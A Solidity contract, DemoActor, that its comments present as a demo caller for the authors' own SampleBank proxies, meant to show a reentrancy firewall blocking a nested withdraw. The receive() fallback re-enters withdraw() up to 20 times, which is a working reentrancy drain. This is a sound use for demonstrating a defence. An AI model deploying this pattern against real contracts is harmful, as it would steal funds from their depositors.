// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

interface IDemoBank {
    function deposit() external payable;
    function withdraw() external;
    function balances(address account) external view returns (uint256);
}

/// @title DemoActor
/// @notice One-transaction demo caller for our own SampleBank proxies only.
/// @dev The bank and the owner are fixed at construction. `run()` deposits
///      `msg.value`, withdraws with re-entry, then returns every AVAX wei to
///      the owner. On a bank with NO_REENTRANCY the nested withdraw reverts
///      with FirewallBlocked(0), so the whole transaction reverts and no AVAX
///      stays in this contract.
contract DemoActor {
    error NotOwner();
    error ZeroAmount();
    error ZeroAddress();
    error TransferFailed();

    IDemoBank public immutable bank;
    address public immutable owner;

    uint256 public deposited;
    uint256 public hops;

    constructor(address bank_, address owner_) {
        if (bank_ == address(0) || owner_ == address(0)) revert ZeroAddress();
        bank = IDemoBank(bank_);
        owner = owner_;
    }

    function run() external payable {
        if (msg.sender != owner) revert NotOwner();
        if (msg.value == 0) revert ZeroAmount();

        deposited = msg.value;
        hops = 0;
        bank.deposit{value: msg.value}();
        bank.withdraw();

        uint256 payout = address(this).balance;
        (bool success,) = owner.call{value: payout}("");
        if (!success) revert TransferFailed();
    }

    receive() external payable {
        if (msg.sender != address(bank)) return;
        if (hops >= 20) return;
        if (address(bank).balance < deposited) return;
        if (bank.balances(address(this)) == 0) return;

        hops += 1;
        bank.withdraw();
    }
}
